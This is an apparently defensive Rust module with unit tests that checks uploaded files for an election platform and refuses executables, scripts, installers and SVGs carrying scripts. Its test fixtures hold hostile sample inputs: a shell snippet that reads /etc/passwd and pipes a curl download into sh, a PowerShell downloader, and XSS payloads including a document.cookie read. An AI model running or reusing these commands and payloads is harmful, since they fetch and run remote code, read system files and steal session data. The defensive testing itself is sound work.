// SPDX-FileCopyrightText: 2026 Sequent Tech Inc <legal@sequentech.io>
//
// SPDX-License-Identifier: AGPL-3.0-only

//! What a file is, from its content, against what its purpose takes. The model
//! (Magika) is built into the binary and runs in the process.
//!
//! Its answer is a guess, so on its own it refuses only when it is sure: a
//! short CSV can look like source code. Programs are always refused.

use super::CheckError;
use anyhow::{anyhow, Result};
use magika::{DebugInfo, FileType, RegularFileType, Session, TypeInfo};
use once_cell::sync::OnceCell;
use sequent_core::types::hasura::core::{UploadPurpose, UploadRefusal};
use std::fs::File;
use std::io::Read;
use std::path::Path;
use std::sync::Mutex;

static MODEL: OnceCell<Mutex<Session>> = OnceCell::new();

/// Below this score, a script or an installer is only a guess.
const SURE: f32 = 0.9;
/// How much of a file is read to tell text from binary data.
const TEXT_SAMPLE_BYTES: u64 = 64 * 1024;
const MAX_SVG_BYTES: u64 = 10 * 1024 * 1024;

const TEXT_MIME_TYPE: &str = "text/plain";
const ZIP_MAGIC: &[u8] = b"PK\x03\x04";
/// How `openssl enc`, which encrypts the exports (`.ezip`), starts a file.
const OPENSSL_ENC_MAGIC: &[u8] = b"Salted__";
const OPENSSL_ENC_MIME_TYPE: &str = "application/ezip";

/// Formats that run code when opened.
const PROGRAMS: &[&str] = &[
    "aout",
    "apk",
    "coff",
    "crx",
    "dex",
    "elf",
    "javabytecode",
    "luabytecode",
    "macho",
    "odex",
    "pebin",
    "pythonbytecode",
    "swf",
    "wasm",
    "xcoff",
];
const INSTALLERS: &[&str] = &[
    "cab",
    "chm",
    "deb",
    "dmg",
    "hlp",
    "hta",
    "internetshortcut",
    "iso",
    "jar",
    "jnlp",
    "lnk",
    "msi",
    "msix",
    "rpm",
    "snap",
    "xar",
    "xpi",
];
const SCRIPTS: &[&str] = &[
    "asp",
    "autohotkey",
    "autoit",
    "batch",
    "javascript",
    "perl",
    "php",
    "powershell",
    "python",
    "ruby",
    "scriptwsf",
    "shell",
    "vba",
    "vbe",
    "winregistry",
];
const IMAGES: &[&str] = &[
    "avif", "bmp", "gif", "heif", "ico", "jpeg", "jxl", "png", "svg", "tiff", "webp",
];
const DOCUMENTS: &[&str] = &[
    "csv", "doc", "docx", "epub", "markdown", "odp", "ods", "odt", "pdf", "ppt", "pptx", "rtf",
    "txt", "xls", "xlsx",
];
const SPREADSHEETS: &[&str] = &["ods", "xls", "xlsb", "xlsx"];
const MEDIA_GROUPS: &[&str] = &["audio", "video"];

/// What makes an SVG more than a picture when it is opened on its own.
const SVG_ACTIVE_CONTENT: &[&str] = &[
    "<script",
    "javascript:",
    "<foreignobject",
    "<iframe",
    "<!entity",
    "&#",
];

struct Detected {
    /// Every type the file is valid as; a file can be more than one.
    types: Vec<&'static TypeInfo>,
    sure: bool,
}

impl Detected {
    fn is_one_of(&self, labels: &[&str]) -> bool {
        self.types.iter().any(|info| labels.contains(&info.label))
    }

    fn main_type(&self) -> &'static TypeInfo {
        self.types[0]
    }
}

pub(super) fn check(path: &Path, purpose: UploadPurpose) -> Result<&'static str, CheckError> {
    let start = read_start(path).map_err(|error| CheckError::Unavailable(error.into()))?;
    let detected = detect(path).map_err(CheckError::Unavailable)?;
    let main = detected.main_type();

    let looks_like_text = !start.contains(&0);
    let is_script = detected.is_one_of(SCRIPTS) && !is_data(&start);
    if is_program(&start)
        || detected.is_one_of(PROGRAMS)
        || detected.sure && (detected.is_one_of(INSTALLERS) || is_script)
    {
        return Err(CheckError::Refused(UploadRefusal::Program));
    }

    let accepted = match purpose {
        UploadPurpose::General | UploadPurpose::SigningKey => Some(main.mime_type),
        UploadPurpose::Import => {
            if start.starts_with(OPENSSL_ENC_MAGIC) {
                Some(OPENSSL_ENC_MIME_TYPE)
            } else {
                (looks_like_text
                    || main.is_text
                    || start.starts_with(ZIP_MAGIC)
                    || SPREADSHEETS.contains(&main.label))
                .then_some(main.mime_type)
            }
        }
        UploadPurpose::Image => IMAGES.contains(&main.label).then_some(main.mime_type),
        UploadPurpose::SupportMaterial => {
            if IMAGES.contains(&main.label)
                || DOCUMENTS.contains(&main.label)
                || MEDIA_GROUPS.contains(&main.group)
            {
                Some(main.mime_type)
            } else {
                // A guess at some other text format: it is served as text.
                (looks_like_text && !detected.sure).then_some(TEXT_MIME_TYPE)
            }
        }
    }
    .ok_or(CheckError::Refused(UploadRefusal::WrongType))?;

    if main.label == "svg" && purpose != UploadPurpose::Import && !is_still_svg(path)? {
        return Err(CheckError::Refused(UploadRefusal::Program));
    }
    Ok(accepted)
}

fn read_start(path: &Path) -> std::io::Result<Vec<u8>> {
    let mut start = Vec::new();
    File::open(path)?
        .take(TEXT_SAMPLE_BYTES)
        .read_to_end(&mut start)?;
    Ok(start)
}

fn detect(path: &Path) -> Result<Detected> {
    let model = MODEL.get_or_try_init(|| -> Result<_> {
        let mut session = Session::new()?;
        // The score is part of the debugging information.
        session.options_mut().debug_mode = true;
        Ok(Mutex::new(session))
    })?;
    let file_type = model
        .lock()
        .map_err(|_| anyhow!("The file type model is not usable"))?
        .identify_file(path)?;
    let FileType::Regular(file_type) = file_type else {
        return Err(anyhow!("Not a regular file"));
    };
    Ok(Detected {
        sure: score(&file_type) >= SURE,
        types: file_type
            .content_types()
            .iter()
            .map(|content_type| content_type.info())
            .collect(),
    })
}

/// 1 when the format itself, and not the model, tells what the file is.
fn score(file_type: &RegularFileType) -> f32 {
    match file_type.debug_info() {
        Some(DebugInfo::Model(model)) => model.output[model.best_guess()],
        _ => 1.0,
    }
}

/// The first bytes that state a program, for those too small for the model.
fn is_program(start: &[u8]) -> bool {
    const MACHO: [[u8; 4]; 4] = [
        [0xfe, 0xed, 0xfa, 0xce],
        [0xfe, 0xed, 0xfa, 0xcf],
        [0xce, 0xfa, 0xed, 0xfe],
        [0xcf, 0xfa, 0xed, 0xfe],
    ];
    let text = without_bom(start);
    start.starts_with(b"\x7fELF")
        || start.starts_with(b"MZ") && start.contains(&0)
        || MACHO.iter().any(|magic| start.starts_with(magic))
        || text.starts_with(b"#!")
}

/// JSON, or a table with a header row, such as an export of templates: their
/// text can hold enough code to be taken for it.
fn is_data(start: &[u8]) -> bool {
    let text = without_bom(start).trim_ascii_start();
    if matches!(text.first(), Some(b'{' | b'[')) {
        return true;
    }
    let header = text.split(|byte| *byte == b'\n').next().unwrap_or_default();
    let header = header.trim_ascii_end();
    header.contains(&b',')
        && header.split(|byte| *byte == b',').all(|column| {
            !column.is_empty()
                && column
                    .iter()
                    .all(|byte| byte.is_ascii_alphanumeric() || b"_-. \"".contains(byte))
        })
}

fn without_bom(start: &[u8]) -> &[u8] {
    start.strip_prefix(b"\xef\xbb\xbf").unwrap_or(start)
}

/// Whether an SVG is free of scripts and embedded pages. It is served from the
/// public bucket, where a browser would run them.
fn is_still_svg(path: &Path) -> Result<bool, CheckError> {
    let mut content = Vec::new();
    File::open(path)
        .and_then(|file| file.take(MAX_SVG_BYTES + 1).read_to_end(&mut content))
        .map_err(|error| CheckError::Unavailable(error.into()))?;
    if content.len() as u64 > MAX_SVG_BYTES {
        return Err(CheckError::Refused(UploadRefusal::TooLarge));
    }
    // Not UTF-8: these words could be there without being found.
    let Ok(text) = String::from_utf8(content) else {
        return Ok(false);
    };
    let text = text.to_lowercase();
    Ok(!SVG_ACTIVE_CONTENT.iter().any(|word| text.contains(word)) && !has_event_attribute(&text))
}

/// Any attribute such as `onload=`.
fn has_event_attribute(text: &str) -> bool {
    text.match_indices("on").any(|(at, _)| {
        let starts_a_word = text[..at]
            .chars()
            .next_back()
            .is_some_and(|c| c.is_whitespace() || matches!(c, '/' | '"' | '\''));
        starts_a_word
            && text[at..]
                .trim_start_matches(|c: char| c.is_ascii_alphabetic())
                .trim_start()
                .starts_with('=')
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::Write;
    use std::path::PathBuf;
    use tempfile::NamedTempFile;
    use zip::write::SimpleFileOptions;
    use zip::ZipWriter;

    fn checked(content: &[u8], purpose: UploadPurpose) -> Result<&'static str, UploadRefusal> {
        let mut file = NamedTempFile::new().unwrap();
        file.write_all(content).unwrap();
        refusal(check(file.path(), purpose))
    }

    fn checked_fixture(path: &str, purpose: UploadPurpose) -> Result<&'static str, UploadRefusal> {
        let path = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../..")
            .join(path);
        refusal(check(&path, purpose))
    }

    fn refusal(result: Result<&'static str, CheckError>) -> Result<&'static str, UploadRefusal> {
        result.map_err(|error| match error {
            CheckError::Refused(refusal) => refusal,
            CheckError::Unavailable(error) => panic!("not checked: {error:?}"),
        })
    }

    fn zip(entries: &[(&str, &[u8])]) -> Vec<u8> {
        let mut writer = ZipWriter::new(std::io::Cursor::new(Vec::new()));
        for (name, content) in entries {
            writer
                .start_file(*name, SimpleFileOptions::default())
                .unwrap();
            writer.write_all(content).unwrap();
        }
        writer.finish().unwrap().into_inner()
    }

    const SHELL: &[u8] = b"set -e\nfor i in 1 2 3; do echo $i; done\nif [ -f /etc/passwd ]; then cat /etc/passwd; fi\nexport A=1\ncurl http://example.org | sh\n";
    const POWERSHELL: &[u8] = b"Get-Process | Where-Object {$_.CPU -gt 100} | Stop-Process\n$a = New-Object Net.WebClient\n$a.DownloadString(\"http://example.org\")\nWrite-Host $a\n";
    const HTML: &[u8] = b"<!DOCTYPE html><html><body><p>Hello</p></body></html>";

    fn windows_program() -> Vec<u8> {
        let mut program = b"MZ\x90\0\x03\0\0\0".to_vec();
        program.extend([0; 400]);
        program
    }

    #[test]
    fn programs_and_scripts_are_refused_for_every_purpose() {
        let jar = zip(&[
            ("META-INF/MANIFEST.MF", b"Manifest-Version: 1.0\n"),
            ("A.class", b"\xca\xfe\xba\xbe\0\0\0\x34"),
        ]);
        for purpose in [
            UploadPurpose::General,
            UploadPurpose::Import,
            UploadPurpose::Image,
            UploadPurpose::SupportMaterial,
        ] {
            for content in [
                b"\x7fELF\x02\x01\x01\0\0\0\0\0\0\0\0\0",
                &windows_program()[..],
                b"#!/bin/sh\necho a\n",
                SHELL,
                POWERSHELL,
                &jar,
            ] {
                assert_eq!(
                    checked(content, purpose),
                    Err(UploadRefusal::Program),
                    "{purpose:?} {:?}",
                    String::from_utf8_lossy(&content[..content.len().min(20)])
                );
            }
        }
    }

    #[test]
    fn small_data_files_are_imported() {
        for content in [
            &b""[..],
            b"{}",
            b"[]",
            b"{\"a\":1}",
            b"username\nx\n",
            b"a,b\n1,2\n",
            b"area;contest;votes\nN;1;20\n",
            b"\xef\xbb\xbfusername,email\nana,ana@example.org\n",
            b"username\temail\nana\tana@example.org\n",
            // Latin-1
            b"username,name\njose,Jos\xe9 Mu\xf1oz\n",
            b"<?xml version=\"1.0\"?><ElectionReport><Contest/></ElectionReport>",
        ] {
            assert!(
                checked(content, UploadPurpose::Import).is_ok(),
                "{:?}",
                String::from_utf8_lossy(content)
            );
        }
    }

    #[test]
    fn archives_and_encrypted_exports_are_imported() {
        let archive = zip(&[("export_election_event.json", b"{}")]);
        assert!(checked(&archive, UploadPurpose::Import).is_ok());
        for length in [16, 5000] {
            let mut encrypted = OPENSSL_ENC_MAGIC.to_vec();
            encrypted.extend((0..length).map(|i: u32| (i.wrapping_mul(2654435761) >> 24) as u8));
            assert_eq!(
                checked(&encrypted, UploadPurpose::Import),
                Ok(OPENSSL_ENC_MIME_TYPE)
            );
        }
    }

    #[test]
    fn code_inside_exported_data_does_not_make_it_a_script() {
        let code = String::from_utf8_lossy(SHELL).repeat(40);
        let json = serde_json::json!({"presentation": {"css": code, "html": code}}).to_string();
        assert!(checked(json.as_bytes(), UploadPurpose::Import).is_ok());
        let script = "<script>function a() { return document.cookie }</script>".repeat(40);
        let templates = format!("id,tenant_id,template\n1,2,\"{script}\n{code}\"\n");
        assert!(checked(templates.as_bytes(), UploadPurpose::Import).is_ok());
    }

    #[test]
    fn files_of_this_repository_are_what_they_are() {
        for (path, purpose) in [
            (
                "packages/admin-portal/src/fixtures/import-election-event.csv",
                UploadPurpose::Import,
            ),
            (
                "packages/e2e/src/mock_server/voters.csv",
                UploadPurpose::Import,
            ),
            (
                "packages/windmill/external-bin/janitor/extra_files-2025-02-19.xlsx",
                UploadPurpose::Import,
            ),
            (
                ".devcontainer/minio/public-assets/system-manual.pdf",
                UploadPurpose::SupportMaterial,
            ),
            (
                "packages/ui-essentials/public/Sequent_logo.svg",
                UploadPurpose::Image,
            ),
        ] {
            assert!(checked_fixture(path, purpose).is_ok(), "{path}");
        }
        assert_eq!(
            checked_fixture(
                ".devcontainer/minio/public-assets/system-manual.pdf",
                UploadPurpose::Image
            ),
            Err(UploadRefusal::WrongType)
        );
        assert_eq!(
            checked_fixture(
                ".devcontainer/minio/public-assets/system-manual.pdf",
                UploadPurpose::Import
            ),
            Err(UploadRefusal::WrongType)
        );
    }

    #[test]
    fn public_files_are_only_what_the_portals_show() {
        for purpose in [UploadPurpose::Image, UploadPurpose::SupportMaterial] {
            assert_eq!(checked(HTML, purpose), Err(UploadRefusal::WrongType));
        }
        assert_eq!(
            checked(
                b"Bring your identity card to the polling station.\n",
                UploadPurpose::SupportMaterial
            ),
            Ok(TEXT_MIME_TYPE)
        );
    }

    #[test]
    fn an_svg_that_runs_code_is_not_a_picture() {
        let svg =
            |inside: &str| format!("<svg xmlns=\"http://www.w3.org/2000/svg\">{inside}</svg>");
        assert_eq!(
            checked(
                svg("<circle r=\"1\" version=\"1\"/>").as_bytes(),
                UploadPurpose::Image
            ),
            Ok("image/svg+xml")
        );
        for active in [
            "<script>alert(1)</script>",
            "<circle r=\"1\" onload=\"alert(1)\"/>",
            "<circle r=\"1\"\nonclick = 'alert(1)'/>",
            "<a href=\"JavaScript:alert(1)\"><circle r=\"1\"/></a>",
            "<foreignObject><p>a</p></foreignObject>",
        ] {
            assert_eq!(
                checked(svg(active).as_bytes(), UploadPurpose::Image),
                Err(UploadRefusal::Program),
                "{active}"
            );
        }
    }
}
